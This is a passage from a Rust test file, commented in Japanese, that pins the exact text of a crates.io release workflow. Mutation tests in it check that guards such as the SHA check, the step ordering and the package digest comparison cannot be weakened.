          elif [ "${HTTP_STATUS}" -ge 200 ] 2>/dev/null && [ "${HTTP_STATUS}" -lt 300 ] 2>/dev/null; then
            GREP_EXIT=0
            grep -qF -- "\"vers\":\"${RELEASE_VERSION}\"" "${INDEX_BODY_FILE}" || GREP_EXIT=$?
            if [ "${GREP_EXIT}" -eq 0 ]; then
              echo "::error::version already published: ${RELEASE_CRATE} ${RELEASE_VERSION} already exists on crates.io."
              exit 1
            elif [ "${GREP_EXIT}" -ne 1 ]; then
              echo "::error::failed to search the crates.io sparse index response (grep exit=${GREP_EXIT}). Check that the runner can read the downloaded index file."
              exit 1
            fi
            VERS_EXIT=0
            grep -qE -- "^\{\"name\":\"${RELEASE_CRATE}\",\"vers\":\"" "${INDEX_BODY_FILE}" || VERS_EXIT=$?
            if [ "${VERS_EXIT}" -eq 1 ]; then
              echo "::error::unexpected crates.io sparse index response: no version record for the target crate found in a successful (2xx) response. Check crates.io status and re-run."
              exit 1
            elif [ "${VERS_EXIT}" -ne 0 ]; then
              echo "::error::failed to search the crates.io sparse index response (grep exit=${VERS_EXIT}). Check that the runner can read the downloaded index file."
              exit 1
            fi
            echo "crate '${RELEASE_CRATE}' has published versions, but '${RELEASE_VERSION}' is not among them; continuing."
          else
            echo "::error::unexpected HTTP status from crates.io sparse index (${URL}, status=${HTTP_STATUS})."
            exit 1
          fi
"###;

/// verify の `cargo package --list` ステップ本体（公開物の一覧を Step Summary へ記録する）。
const VERIFY_PACKAGE_LIST_STEP: &str = r###"      - name: "verify: cargo package --list"
        env:
          RELEASE_VERSION: ${{ inputs.version }}
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target
        run: |
          set -euo pipefail
          {
            echo "## cargo package --list: ${RELEASE_CRATE} ${RELEASE_VERSION}"
            echo '```'
            cargo package --list -p "${RELEASE_CRATE}" --locked
            echo '```'
          } >> "${GITHUB_STEP_SUMMARY}"
"###;

/// verify の dry-run ステップ本体（publish の前提となる事前の検証ビルド）。
const VERIFY_DRY_RUN_STEP: &str = r###"      - name: "verify: cargo publish --dry-run"
        env:
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target
        run: |
          set -euo pipefail
          cargo publish --dry-run -p "${RELEASE_CRATE}" --locked
"###;

/// build の照合・展開ステップ本体（イシュー #3943・codex round 8 の P1）。Setup の直後、ビルドコードを実行する
/// 唯一のステップ（検証ビルド）の直前に置く。`--no-verify` で .crate を作って package の値と照合し、照合した
/// ファイルそのものを専用ディレクトリへ展開して読み取り専用にする。
const BUILD_EXTRACT_STEP: &str = r###"      - name: "build: パッケージのダイジェスト照合と展開"
        env:
          EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-verify-package-target
        run: |
          set -euo pipefail
          package_crate() {
            cargo package -p "${RELEASE_CRATE}" --locked --no-verify
            crates=( "${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-"[0-9]*.crate )
            if [ "${#crates[@]}" -ne 1 ] || [ ! -f "${crates[0]}" ]; then
              echo "::error::expected exactly one packaged .crate file for the release crate."
              exit 1
            fi
            crate_sha256="$(sha256sum -- "${crates[0]}" | cut -d ' ' -f 1)"
            if [[ ! "${crate_sha256}" =~ ^[0-9a-f]{64}$ ]]; then
              echo "::error::the computed package digest is not a 64-character lowercase hexadecimal value."
              exit 1
            fi
          }
          require_expected_digest() {
            if [[ ! "${EXPECTED_CRATE_SHA256}" =~ ^[0-9a-f]{64}$ ]]; then
              echo "::error::the package digest from the package job is missing or malformed."
              exit 1
            fi
          }
          compare_digest() {
            if [ "${crate_sha256}" != "${EXPECTED_CRATE_SHA256}" ]; then
              echo "::error::package digest mismatch: expected ${EXPECTED_CRATE_SHA256}, actual ${crate_sha256}. The toolchain or Cargo may differ between the jobs."
              exit 1
            fi
          }
          require_expected_digest
          package_crate
          compare_digest
          extract_dir="${RUNNER_TEMP}/fandhe-frontend-release-extract"
          if [ -e "${extract_dir}" ] || [ -L "${extract_dir}" ]; then
            echo "::error::the package extraction directory already exists."
            exit 1
          fi
          mkdir -- "${extract_dir}"
          tar -xzf "${crates[0]}" -C "${extract_dir}"
          extracted=( "${extract_dir}/${RELEASE_CRATE}-"[0-9]* )
          shopt -s nullglob dotglob
          entries=( "${extract_dir}"/* )
          shopt -u nullglob dotglob
          if [ "${#extracted[@]}" -ne 1 ] || [ "${#entries[@]}" -ne 1 ] || [ "${entries[0]}" != "${extracted[0]}" ] || [ ! -d "${extracted[0]}" ] || [ -L "${extracted[0]}" ]; then
            echo "::error::expected exactly one extracted package directory for the release crate."
            exit 1
          fi
          chmod -R a-w "${extract_dir}"
"###;

/// build の検証ビルドのステップ本体（イシュー #3943・codex round 8 の P1）。照合・展開の直後（build の最後の
/// ステップ）に、展開先の固定パスを再計算してパッケージ単体をビルドする（cwd はリポジトリのルートのまま。
/// rustup・Cargo の設定を同じ条件で効かせる）。
const BUILD_COMPILE_STEP: &str = r###"      - name: "build: 展開したパッケージの検証ビルド"
        env:
          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-verify-build-target
        run: |
          set -euo pipefail
          extracted=( "${RUNNER_TEMP}/fandhe-frontend-release-extract/${RELEASE_CRATE}-"[0-9]* )
          if [ "${#extracted[@]}" -ne 1 ] || [ ! -d "${extracted[0]}" ] || [ -L "${extracted[0]}" ] || [ ! -f "${extracted[0]}/Cargo.toml" ]; then
            echo "::error::expected exactly one extracted package directory for the release crate."
            exit 1
          fi
          cargo build --locked --manifest-path "${extracted[0]}/Cargo.toml"
"###;

/// `VERIFY_STEP_NAMES` と同じ並びの verify ステップ本体（添字で対応させる）。設定検査は publish の定数を
/// そのまま使い、package・build・verify・publish で同一であることを構造的に固定する（codex round 9 の P1）。
const VERIFY_STEPS: [&str; 9] = [
    VERIFY_GUARD_SHA_STEP,
    VERIFY_CHECKOUT_STEP,
    PUBLISH_CONFIG_GUARD_STEP,
    VERIFY_SETUP_STEP,
    VERIFY_GUARD_VERSION_FORMAT_STEP,
    VERIFY_GUARD_CARGO_VERSION_STEP,
    VERIFY_GUARD_PUBLISHED_STEP,
    VERIFY_PACKAGE_LIST_STEP,
    VERIFY_DRY_RUN_STEP,
];

/// build ジョブのヘッダ（`build:` から `steps:` の直前まで、コメント除去後）の固定内容（codex round 8 の P1）。
/// package の出力（ダイジェスト）だけを受け取り（`needs: package`）、ジョブ出力（`outputs`）と `environment` を
/// 持たず、OIDC 権限を持たない（`contents: read` のみ）。
const BUILD_JOB_HEADER: &str = "  build:
    name: \"build: 照合済みパッケージの検証ビルド (${{ inputs.crate }})\"
    needs: package
    runs-on: ubuntu-latest
    timeout-minutes: 30
    permissions:
      contents: read
    env:
      RELEASE_CRATE: ${{ inputs.crate }}
";

/// build ジョブのステップ列の許可リスト（コメント除去後・ステップ名）。
const BUILD_STEP_NAMES: [&str; 6] = [
    "\"guard: 承認 SHA（expected_sha）の検証\"",
    "Checkout",
    "\"guard: Cargo と rustup の設定の検査\"",
    "Setup Rust toolchain",
    BUILD_EXTRACT_NAME,
    BUILD_COMPILE_NAME,
];

/// build の setup（rustup）ステップ本体（publish と同じ形。エラー文のジョブ名だけが異なる）。
const BUILD_SETUP_STEP: &str = r###"      - name: Setup Rust toolchain
        run: |
          set -euo pipefail
          if ! command -v rustup >/dev/null 2>&1 || ! rustup --version >/dev/null 2>&1; then
            echo "::error::environment error: rustup is not available on this runner (not installed or broken). Network installation is intentionally not performed in the release jobs."
            exit 1
          fi
          rustup show
"###;

/// `BUILD_STEP_NAMES` と同じ並びの build ステップ本体。承認 SHA 検証・Checkout・設定検査は publish の定数を
/// そのまま使い、package・build・publish で同一であることを構造的に固定する（設定検査は verify も同一）。
const BUILD_STEPS: [&str; 6] = [
    PUBLISH_GUARD_STEP,
    PUBLISH_CHECKOUT_STEP,
    PUBLISH_CONFIG_GUARD_STEP,
    BUILD_SETUP_STEP,
    BUILD_EXTRACT_STEP,
    BUILD_COMPILE_STEP,
];

/// build ジョブのヘッダ（`steps:` より前）が固定内容と完全一致すること。
fn check_build_header(contents: &str) -> Result<(), String> {
    let Jobs { build, .. } = jobs(contents)?;
    check_header("build", &build, BUILD_JOB_HEADER)
}

/// build ジョブのステップ列の全文固定（codex round 8 の P1）。照合済みの .crate を検証ビルドするジョブのため、
/// ステップの追加・削除・並べ替えと各ステップ本体の変更を拒否する。
fn check_build_steps(contents: &str) -> Result<(), String> {
    let Jobs { build, .. } = jobs(contents)?;
    check_step_list("build", &build, &BUILD_STEP_NAMES, &BUILD_STEPS)
}

/// verify ジョブのヘッダ（`steps:` より前）が固定内容と完全一致すること。
fn check_verify_header(contents: &str) -> Result<(), String> {
    let Jobs { verify, .. } = jobs(contents)?;
    check_header("verify", &verify, VERIFY_JOB_HEADER)
}

/// verify ジョブのステップ列の全文固定。publish は `--no-verify` で検証ビルドを行わず、同じ run の
/// build（照合済みパッケージの検証ビルド）と verify（`needs: [package, build, verify]`・同じ `github.sha`・
/// `--locked` の `cargo publish --dry-run`）の成功に依存する。このため verify の全ステップを、(1) どのステップも `if` / `continue-on-error` を持たない、
/// (2) ステップ名の並びが許可リストと一致する、(3) 各ステップ本体（`env` / `shell` /
/// `working-directory` / `run` / `uses` を含む）が固定内容と完全一致する、の 3 段で固定する。
/// 間のステップによる作業ツリー・PATH・環境変数の差し替えと、ステップの追加・削除・並べ替えを拒否する。
fn check_verify_steps(contents: &str) -> Result<(), String> {
    let Jobs { verify, .. } = jobs(contents)?;
    check_step_list("verify", &verify, &VERIFY_STEP_NAMES, &VERIFY_STEPS)
}

/// `steps:` がジョブの最後のキーであること（`steps:` の後ろのジョブレベルのキー
/// `defaults` / `container` / `services` 等は、ヘッダ検査・`split_steps` のどちらも見ないため別途拒否する）。
fn check_steps_is_last_job_key(contents: &str) -> Result<(), String> {
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(contents)?;
    for (name, job) in [
        ("package", package),
        ("build", build),
        ("verify", verify),
        ("publish", publish),
    ] {
        let at = job
            .find("\n    steps:\n")
            .ok_or(format!("{name} に steps が無い"))?;
        for l in job[at + 1..].lines().skip(1) {
            let indent = l.len() - l.trim_start().len();
            if !l.trim().is_empty() && indent == 4 {
                return Err(format!(
                    "`{name}` の `steps:` の後ろにジョブレベルのキーがある: {l}"
                ));
            }
        }
    }
    Ok(())
}

/// `jobs:` 直下（インデント 2 のキー）のジョブ名が `package` → `build` → `verify` → `publish` の 4 つだけであること
/// （イシュー #3943・codex round 8 の P1）。`environment: crates-io-release` を持つ追加ジョブ等の混入を拒否する。
fn check_job_names(contents: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    let mut names: Vec<String> = Vec::new();
    let mut in_jobs = false;
    for l in body.lines() {
        if l.starts_with("jobs:") {
            in_jobs = true;
            continue;
        }
        if !in_jobs || l.trim().is_empty() {
            continue;
        }
        if !l.starts_with(' ') {
            break;
        }
        if l.starts_with("  ") && !l.starts_with("   ") {
            names.push(l.trim().to_string());
        }
    }
    if names != ["package:", "build:", "verify:", "publish:"] {
        return Err(format!(
            "`jobs:` 直下のジョブが `package` → `build` → `verify` → `publish` の 4 つだけでない: {names:?}"
        ));
    }
    Ok(())
}

/// ステップ本体・ジョブヘッダ・ワークフロー直下のキーの全文固定（イシュー #3944・#3943）。
fn check_pinned_text(contents: &str) -> Result<(), String> {
    check_no_comment_lines_in_block_scalars(contents)?;
    check_publish_steps(contents)?;
    check_publish_header(contents)?;
    check_top_level_keys(contents)?;
    check_job_names(contents)?;
    check_package_header(contents)?;
    check_package_steps(contents)?;
    check_build_header(contents)?;
    check_build_steps(contents)?;
    check_verify_header(contents)?;
    check_verify_steps(contents)?;
    check_steps_is_last_job_key(contents)
}

/// 全文固定（`check_pinned_text`）を除く検査。範囲判定・ガード検知など個別の論理を試すテストが使う。
fn check_all_without_pinned_text(contents: &str) -> Result<(), String> {
    check_input(contents)?;
    check_token_only_in_steps(contents)?;
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(contents)?;
    for (name, job) in [
        ("package", &package),
        ("build", &build),
        ("verify", &verify),
        ("publish", &publish),
    ] {
        check_job(name, job)?;
        check_steps_up_to_token(name, job)?;
        check_job_level_keys(name, job)?;
    }
    check_checkout_with("package", &package, true)?;
    check_checkout_with("build", &build, true)?;
    check_checkout_with("verify", &verify, false)?;
    check_checkout_with("publish", &publish, true)?;
    check_publish_extras(&publish)?;
    check_publish_pinned_uses(contents)?;
    check_build_pinned_uses(contents)?;
    check_verify_pinned_uses(contents)?;
    check_package_pinned_uses(contents)?;
    check_token_secret_only_in_publish(contents)?;
    check_no_secrets_reference(contents)?;
    check_trusted_publishing(contents)?;
    check_no_yaml_anchor(contents)
}

fn check_all(contents: &str) -> Result<(), String> {
    check_all_without_pinned_text(contents)?;
    check_pinned_text(contents)
}

#[test]
fn release_workflow_satisfies_expected_sha_contract() {
    if let Err(msg) = check_all(&read_release_workflow()) {
        panic!("{msg}");
    }
}

/// 実ファイルへ変異を加えたとき契約が FAIL すること（ガードの形骸化検知）。
/// `all = true` は全箇所を一度に置換する。`all = false` は、`from` を含むジョブ（`JOB_ORDER`）ごとに
/// そのジョブ内の最初の 1 箇所だけを置換した変異を別々に作り、どれも拒否されることを確かめる
/// （イシュー #3943 で package が先頭に入り、「ファイル内の最初の 1 箇所」が verify を指さなくなったため。
/// package・build・verify・publish のどれか 1 つへの変異も見逃さない）。どのジョブにも無い（`on:` の入力等）
/// 場合はファイル内の最初の 1 箇所を置換する。
fn assert_mutation_rejected(from: &str, to: &str, all: bool) {
    let src = read_release_workflow();
    assert!(
        src.contains(from),
        "変異元の文字列が実ファイルに無い: {from}"
    );
    let mutants: Vec<(String, String)> = if all {
        vec![("全箇所".to_string(), src.replace(from, to))]
    } else {
        let per_job: Vec<(String, String)> = JOB_ORDER
            .iter()
            .filter(|job| {
                let (a, b) = raw_job_range(&src, job);
                src[a..b].contains(from)
            })
            .map(|job| (job.to_string(), replace_in_job(&src, job, from, to)))
            .collect();
        if per_job.is_empty() {
            vec![("最初の 1 箇所".to_string(), src.replacen(from, to, 1))]
        } else {
            per_job
        }
    };
    for (label, mutated) in mutants {
        assert_ne!(src, mutated);
        assert!(
            check_all(&mutated).is_err(),
            "変異 `{from}` -> `{to}`（{label}）が検知されなかった"
        );
    }
}

#[test]
fn mutation_removing_empty_check_is_rejected() {
    let from = "-z \"${RELEASE_EXPECTED_SHA}\"";
    assert_mutation_rejected(from, "-n \"x\"", false);
    // verify だけ残して publish 側を壊す（逆順の 1 箇所）も検知する。
    let src = read_release_workflow();
    let last = src.rfind(from).expect("空値チェックが無い");
    let mutated = format!("{}-n \"x\"{}", &src[..last], &src[last + from.len()..]);
    assert!(check_all(&mutated).is_err(), "publish 側の欠落を見逃した");
}

#[test]
fn mutation_removing_mismatch_check_is_rejected() {
    let from = "!= \"${RELEASE_RUN_SHA}\"";
    assert_mutation_rejected(from, "== \"x\"", false);
    let src = read_release_workflow();
    let last = src.rfind(from).expect("不一致チェックが無い");
    let mutated = format!("{}== \"x\"{}", &src[..last], &src[last + from.len()..]);
    assert!(check_all(&mutated).is_err(), "publish 側の欠落を見逃した");
}

#[test]
fn mutation_removing_exit_is_rejected() {
    // guard ステップ内の `exit 1` を 1 つ潰して 2 個にする（package・build・verify・publish のそれぞれ）。
    let src = read_release_workflow();
    for job in JOB_ORDER {
        let (start, _) = raw_job_range(&src, job);
        let at = start + src[start..].find(GUARD_STEP_NAME).expect("guard が無い");
        let exit_at = at + src[at..].find("exit 1").expect("exit が無い");
        let mutated = format!(
            "{}true{}",
            &src[..exit_at],
            &src[exit_at + "exit 1".len()..]
        );
        assert!(
            check_all(&mutated).is_err(),
            "{job}: exit 1 の欠落が検知されなかった"
        );
    }
}

#[test]
fn mutation_adding_if_or_continue_on_error_to_guard_is_rejected() {
    let name_line = format!("- name: \"{GUARD_STEP_NAME}\"");
    for line in ["if: false", "continue-on-error: true"] {
        let to = format!("{name_line}\n        {line}");
        assert_mutation_rejected(&name_line, &to, false);
        // publish 側のみ（最後の 1 箇所）への付与も検知する。
        let src = read_release_workflow();
        let last = src.rfind(&name_line).expect("guard が無い");
        let mutated = format!("{}{to}{}", &src[..last], &src[last + name_line.len()..]);
        assert!(
            check_all(&mutated).is_err(),
            "publish 側の `{line}` を見逃した"
        );
    }
}

#[test]
fn mutation_publish_needs_and_continue_on_error_are_rejected() {
    // publish は build・verify の成功と package のダイジェストのすべてを前提にする（イシュー #3943・
    // codex round 8 の P1）。
    for to in [
        "needs: []",
        "needs: verify",
        "needs: package",
        "needs: [verify, package]",
        "needs: [package]",
        "needs: [package, verify]",
        "needs: [package, build]",
    ] {
        assert_mutation_rejected("needs: [package, build, verify]", to, false);
        let m = read_release_workflow().replacen("needs: [package, build, verify]", to, 1);
        let Jobs { publish, .. } = jobs(&m).expect("範囲");
        let e = check_publish_extras(&publish).expect_err(to);
        assert!(e.contains("needs: [package, build, verify]"), "{to}: {e}");
    }
    // build の `needs: package` の削除・変更も拒否する（ダイジェストを受け取れない）。
    for to in [
        "",
        "    needs: publish\n",
        "    needs: [package, publish]\n",
    ] {
        let m = read_release_workflow().replacen("    needs: package\n", to, 1);
        assert_check_rejects(check_build_job, &m, "build は `needs: package`", to);
        assert_rejected_text(&m, to);
    }
    assert_mutation_rejected(
        "\n    environment: crates-io-release\n",
        "\n    environment: crates-io-release\n    continue-on-error: true\n",
        false,
    );
}

#[test]
fn mutation_checkout_ref_outside_checkout_step_is_rejected() {
    // 他ステップに `ref: ${{ github.sha }}` があっても、Checkout 内に無ければ FAIL する。
    // package・publish の Checkout から `ref` を外し、同じジョブの別ステップへ移す（イシュー #3943）。
    let src = read_release_workflow();
    for (job, other) in [
        (
            "publish",
            "- name: \"publish: cargo publish と公開物のダイジェストの事後照合\"",
        ),
        ("package", "- name: \"package: パッケージのダイジェスト\""),
    ] {
        let removed = replace_in_job(&src, job, "          ref: ${{ github.sha }}\n", "");
        let moved = replace_in_job(
            &removed,
            job,
            other,
            &format!("{other}\n        with:\n          ref: ${{{{ github.sha }}}}"),
        );
        assert_ne!(removed, moved);
        assert!(
            check_all(&moved).is_err(),
            "{job}: Checkout 外の ref が受理された"
        );
    }
}

#[test]
fn mutation_renaming_guard_step_is_rejected() {
    assert_mutation_rejected(
        &format!("- name: \"{GUARD_STEP_NAME}\""),
        "- name: \"renamed\"",
        true,
    );
}

#[test]
fn mutation_removing_input_default_is_rejected() {
    assert_mutation_rejected(
        "required: false\n        default: \"\"",
        "required: true",
        false,
    );
}

/// ジョブ `job` の範囲内で最初に現れる `anchor` の直前へ `frag` を差し込む。
fn insert_before_in_job(src: &str, job: &str, anchor: &str, frag: &str) -> String {
    replace_in_job(src, job, anchor, &format!("{frag}{anchor}"))
}

/// `from` の最後の出現を `to` へ置換した文字列（publish 側のみへの変異用）。
fn replace_last(src: &str, from: &str, to: &str) -> String {
    let at = src.rfind(from).expect("変異元の文字列が実ファイルに無い");
    format!("{}{to}{}", &src[..at], &src[at + from.len()..])
}

#[test]
fn mutation_if_or_continue_on_error_after_run_is_rejected() {
    // `run:` ブロックの後ろ（次ステップの直前）へ置いても検出する。
    let next = "      - name: Checkout\n";
    for line in ["if: false", "continue-on-error: true"] {
        let src = read_release_workflow();
        for job in ["package", "verify"] {
            let mutated = insert_before_in_job(&src, job, next, &format!("        {line}\n"));
            assert!(check_all(&mutated).is_err(), "{job} の run 後 `{line}`");
        }
        let mutated = replace_last(&src, next, &format!("        {line}\n{next}"));
        assert!(check_all(&mutated).is_err(), "publish の run 後 `{line}`");
    }
}

#[test]
fn guard_script_body_mentioning_keys_is_not_a_false_positive() {
    // run 本文（ブロックスカラー）中の `if:` / `continue-on-error:` はステップ直下のキーではない。
    let anchor = "          set -euo pipefail\n          if [ \"${RELEASE_MODE}\" = \"publish\" ]";
    let src = read_release_workflow();
    assert!(src.contains(anchor), "変異元が無い");
    let to = anchor.replacen(
        "set -euo pipefail\n",
        "set -euo pipefail\n          : \"if: x continue-on-error: y\"\n",
        1,
    );
    let mutated = src.replace(anchor, &to);
    assert_ne!(src, mutated);
    if let Err(msg) = check_all_without_pinned_text(&mutated) {
        panic!("run 本文中のキー文字列を誤検出した: {msg}");
    }
}

#[test]
fn mutation_inverted_reject_branch_is_rejected_by_execution() {
    // 形式検査の極性を反転しても、断片の照合ではなく実行結果で拒否される。
    let from = "[[ ! \"${RELEASE_EXPECTED_SHA}\" =~";
    assert_mutation_rejected(from, "[[ \"${RELEASE_EXPECTED_SHA}\" =~", false);
    let src = read_release_workflow();
    let mutated = replace_last(&src, from, "[[ \"${RELEASE_EXPECTED_SHA}\" =~");
    assert!(
        check_all(&mutated).is_err(),
        "publish 側の極性反転を見逃した"
    );
}

#[test]
fn mutation_exit_zero_in_reject_branch_is_rejected_by_execution() {
    // 各ジョブの承認 SHA 検証の最初の `exit 1` を `exit 0` にする（イシュー #3943 で 3 ジョブ）。
    let src = read_release_workflow();
    for job in JOB_ORDER {
        let (start, _) = raw_job_range(&src, job);
        let at = start + src[start..].find(GUARD_STEP_NAME).expect("guard が無い");
        let exit_at = at + src[at..].find("exit 1").expect("exit が無い");
        let mutated = format!("{}exit 0{}", &src[..exit_at], &src[exit_at + 6..]);
        assert!(check_all(&mutated).is_err(), "{job}");
    }
}

#[test]
fn mutation_unnamed_step_before_guard_is_rejected() {
    for step in [
        "      - run: echo hi\n",
        "      - uses: actions/checkout@v0\n",
    ] {
        let anchor = format!("    steps:\n      - name: \"{GUARD_STEP_NAME}\"");
        let to = format!("    steps:\n{step}      - name: \"{GUARD_STEP_NAME}\"");
        assert_mutation_rejected(&anchor, &to, false);
        let src = read_release_workflow();
        let mutated = replace_last(&src, &anchor, &to);
        assert!(check_all(&mutated).is_err(), "publish 先頭への `{step}`");
    }
}

#[test]
fn mutation_checkout_ref_moved_to_env_is_rejected() {
    let src = read_release_workflow();
    let ref_line = "          ref: ${{ github.sha }}\n";
    assert!(src.contains(ref_line));
    for job in ["package", "publish"] {
        let removed = replace_in_job(&src, job, ref_line, "");
        let mutated = replace_in_job(
            &removed,
            job,
            "        with:\n",
            &format!("        env:\n{ref_line}        with:\n"),
        );
        assert_ne!(removed, mutated);
        assert!(check_all(&mutated).is_err(), "{job}: env.ref が受理された");
    }
}

#[test]
fn mutation_publish_if_with_status_functions_is_rejected() {
    let cond = "    if: ${{ inputs.mode == 'publish' }}";
    for to in [
        "    if: ${{ always() && inputs.mode == 'publish' }}",
        "    if: ${{ failure() || inputs.mode == 'publish' }}",
        "    if: ${{ cancelled() || inputs.mode == 'publish' }}",
        "    if: ${{ inputs.mode == 'dry-run-only' }}",
        "    if: ${{ true }}",
    ] {
        assert_mutation_rejected(cond, to, false);
    }
    // `if:` 自体の削除も拒否する。
    assert_mutation_rejected(&format!("{cond}\n"), "", false);
}

#[test]
fn mutation_env_vars_moved_to_with_or_changed_are_rejected() {
    let src = read_release_workflow();
    // env: ブロックを with: へ置き換える（guard の `env:` + RELEASE_MODE 行が起点）。
    let from = "        env:\n          RELEASE_MODE: ${{ inputs.mode }}";
    let to = "        with:\n          RELEASE_MODE: ${{ inputs.mode }}";
    assert!(src.contains(from));
    for job in JOB_ORDER {
        assert!(
            check_all(&replace_in_job(&src, job, from, to)).is_err(),
            "{job} の with 移動"
        );
    }
    // 式の変更（3 変数それぞれ、package / build / verify / publish のそれぞれ）。
    for (var, expr, bad) in [
        ("RELEASE_MODE", "${{ inputs.mode }}", "${{ inputs.crate }}"),
        (
            "RELEASE_EXPECTED_SHA",
            "${{ inputs.expected_sha }}",
            "${{ inputs.version }}",
        ),
        ("RELEASE_RUN_SHA", "${{ github.sha }}", "${{ github.ref }}"),
    ] {
        let from = format!("          {var}: {expr}\n");
        let to = format!("          {var}: {bad}\n");
        for job in JOB_ORDER {
            assert!(
                check_all(&replace_in_job(&src, job, &from, &to)).is_err(),
                "{var} {job}"
            );
        }
    }
}

#[test]
fn mutation_quoted_if_and_continue_on_error_are_rejected() {
    let src = read_release_workflow();
    let next = "      - name: Checkout\n";
    let name_line = format!("      - name: \"{GUARD_STEP_NAME}\"\n");
    for key in [
        "\"if\": false",
        "'if': false",
        "\"continue-on-error\": true",
        "'continue-on-error': true",
        "\"if\" : false",
        "? if",
    ] {
        for job in JOB_ORDER {
            // run: の前（guard の name 直後）
            let before = replace_in_job(
                &src,
                job,
                &name_line,
                &format!("{name_line}        {key}\n"),
            );
            assert!(check_all(&before).is_err(), "run 前 `{key}`（{job}）");
            // run: の後（次ステップの直前）
            let after = insert_before_in_job(&src, job, next, &format!("        {key}\n"));
            assert!(check_all(&after).is_err(), "run 後 `{key}`（{job}）");
        }
    }
}

#[test]
fn mutation_quoted_job_level_keys_are_rejected() {
    for line in [
        "    \"continue-on-error\": true\n",
        "    'continue-on-error': true\n",
    ] {
        assert_mutation_rejected(
            "\n    environment: crates-io-release\n",
            &format!("\n    environment: crates-io-release\n{line}"),
            false,
        );
    }
    // 引用符付きの `if` へ書き換えても、値が想定と異なれば拒否される（正規化されて検査に通る）。
    assert_mutation_rejected(
        "    if: ${{ inputs.mode == 'publish' }}",
        "    \"if\": ${{ always() }}",
        false,
    );
}

#[test]
fn guard_script_body_with_quoted_keys_is_not_a_false_positive() {
    let anchor = "          set -euo pipefail\n          if [ \"${RELEASE_MODE}\" = \"publish\" ]";
    let src = read_release_workflow();
    assert!(src.contains(anchor));
    let to = anchor.replacen(
        "set -euo pipefail\n",
        "set -euo pipefail\n          : '\"if\": 1 '\"'\"'continue-on-error'\"'\"': 2'\n",
        1,
    );
    let mutated = src.replace(anchor, &to);
    if let Err(msg) = check_all_without_pinned_text(&mutated) {
        panic!("run 本文中の引用符付きキー文字列を誤検出した: {msg}");
    }
}

#[test]
fn mutation_guard_shell_other_than_bash_is_rejected() {
    let src = read_release_workflow();
    let from = "        shell: bash\n";
    assert!(src.contains(from));
    let to = "        shell: bash -n {0}\n";
    // 各ジョブで最初の `shell: bash` は承認 SHA 検証ステップのもの。
    for job in JOB_ORDER {
        assert!(
            check_all(&replace_in_job(&src, job, from, to)).is_err(),
            "{job}"
        );
    }
}

#[test]
fn mutation_status_function_if_on_token_steps_is_rejected() {
    let src = read_release_workflow();
    // トークン確認ステップ・公開ステップ・その前のステップ（Setup / Checkout）へ付与する。
    for name_line in [
        AUTH_STEP_NAME_LINE,
        "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
        "      - name: Setup Rust toolchain\n",
        "      - name: Checkout\n",
    ] {
        assert!(src.contains(name_line), "{name_line}");
        for line in [
            "if: ${{ always() }}",
            "if: failure()",
            "if: cancelled()",
            "if: ${{ always() && inputs.mode == 'publish' }}",
            "continue-on-error: true",
            "\"if\": ${{ failure() }}",
        ] {
            let mutated = replace_last(&src, name_line, &format!("{name_line}        {line}\n"));
            assert!(
                check_all(&mutated).is_err(),
                "`{line}` を {name_line} へ付与したものが受理された"
            );
        }
    }
}

#[test]
fn mutation_expected_sha_input_keys_are_rejected() {
    let src = read_release_workflow();
    let tail = "        type: string\n        required: false\n        default: \"\"\n";
    assert!(src.contains(tail));
    for to in [
        "        type: string\n        required: true\n        default: \"\"\n",
        "        type: boolean\n        required: false\n        default: \"\"\n",
        "        type: string\n        required: false\n        default: abc\n",
        "        type: string\n        default: \"\"\n",
    ] {
        assert!(check_all(&src.replacen(tail, to, 1)).is_err(), "{to}");
    }
    // required を削除し、description 内に同じ文字列を書いても通らない。
    let desc = "        description: \"承認済みコミットの完全 SHA";
    let mutated = src
        .replacen(tail, "        type: string\n        default: \"\"\n", 1)
        .replacen(
            desc,
            "        description: \"required: false 承認済みコミットの完全 SHA",
            1,
        );
    assert_ne!(mutated, src);
    assert!(
        check_all(&mutated).is_err(),
        "description 内の required: false で受理された"
    );
}

#[test]
fn mutation_unknown_if_forms_on_token_steps_are_rejected_by_inversion() {
    // 拒否リストでは通ってしまう表記も、許可リスト（現行は `if` 無し）との完全一致で拒否される。
    let src = read_release_workflow();
    for name_line in [
        "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n",
        AUTH_STEP_NAME_LINE,
        "      - name: Checkout\n",
    ] {
        for line in [
            "if: ${{ !success() }}",
            "if: success() || failure()",
            "if: ${{ success() }}",
            "if: true",
            "if: ${{ inputs.mode == 'publish' }}",
        ] {
            let mutated = replace_last(&src, name_line, &format!("{name_line}        {line}\n"));
            assert!(
                check_all(&mutated).is_err(),
                "`{line}` を {name_line} へ付与したものが受理された"
            );
        }
    }
}

#[test]
fn mutation_bare_dash_step_before_guard_is_rejected() {
    let src = read_release_workflow();
    let anchor = format!("    steps:\n      - name: \"{GUARD_STEP_NAME}\"");
    let to =
        format!("    steps:\n      -\n        run: echo hi\n      - name: \"{GUARD_STEP_NAME}\"");
    // 最初のステップより前に項目外の行があっても捨てずに拒否する。
    let junk = format!("    steps:\n      junk: x\n      - name: \"{GUARD_STEP_NAME}\"");
    for job in JOB_ORDER {
        assert!(
            check_all(&replace_in_job(&src, job, &anchor, &to)).is_err(),
            "{job}"
        );
        assert!(
            check_all(&replace_in_job(&src, job, &anchor, &junk)).is_err(),
            "{job} junk"
        );
    }
}

#[test]
fn split_steps_rejects_non_canonical_step_starts_and_accepts_block_scalars() {
    // `-` 単独行・空白 2 つ以上・タブは、続くキーを隠せるため分割ではなく拒否する（反転判定）。
    for job in [
        "\n    steps:\n      -\n        name: a\n        if: false\n",
        "\n    steps:\n      -  name: a\n         if: false\n",
        "\n    steps:\n      - name: a\n      -\tname: b\n",
        "\n    steps:\n      - name: a\n       if: false\n",
        "\n    steps:\n      - name: a\n     - name: b\n",
    ] {
        assert!(split_steps(job).is_err(), "{job:?}");
    }
